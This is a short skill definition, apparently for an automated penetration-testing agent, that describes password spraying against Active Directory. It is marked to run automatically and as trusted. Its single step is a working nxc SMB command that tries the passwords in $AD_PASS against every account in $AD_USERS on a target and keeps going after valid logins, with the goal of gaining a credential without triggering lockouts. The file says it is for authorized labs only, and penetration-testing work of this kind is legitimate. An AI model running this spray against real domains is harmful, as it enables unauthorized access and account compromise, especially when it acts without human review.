---
id: gap-active-directory-password-spray
name: Password spraying
description: Spray a small password list across domain users while respecting lockout policy.
category: active-directory
triggers: [password spray, spray, lockout, smb]
tools: [nxc, smbclient]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 84
network: true
validation: authored
version: 1.0.0
level: technique
depends_on: [active-directory-category-overview, gap-active-directory-dcsync]
references: [skill:active-directory-category-overview, skill:gap-active-directory-dcsync]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# Password spray

Authorized lab only. Set `AD_USERS` and `AD_PASS`.

## Steps

### 1. Check policy and spray carefully

```bash
: "${AD_USERS:?set AD_USERS}" "${AD_PASS:?set AD_PASS}"
nxc smb "{target}" -u "$AD_USERS" -p "$AD_PASS" --continue-on-success 2>&1 | tail -80
```

## Expected

A valid credential without locking accounts.
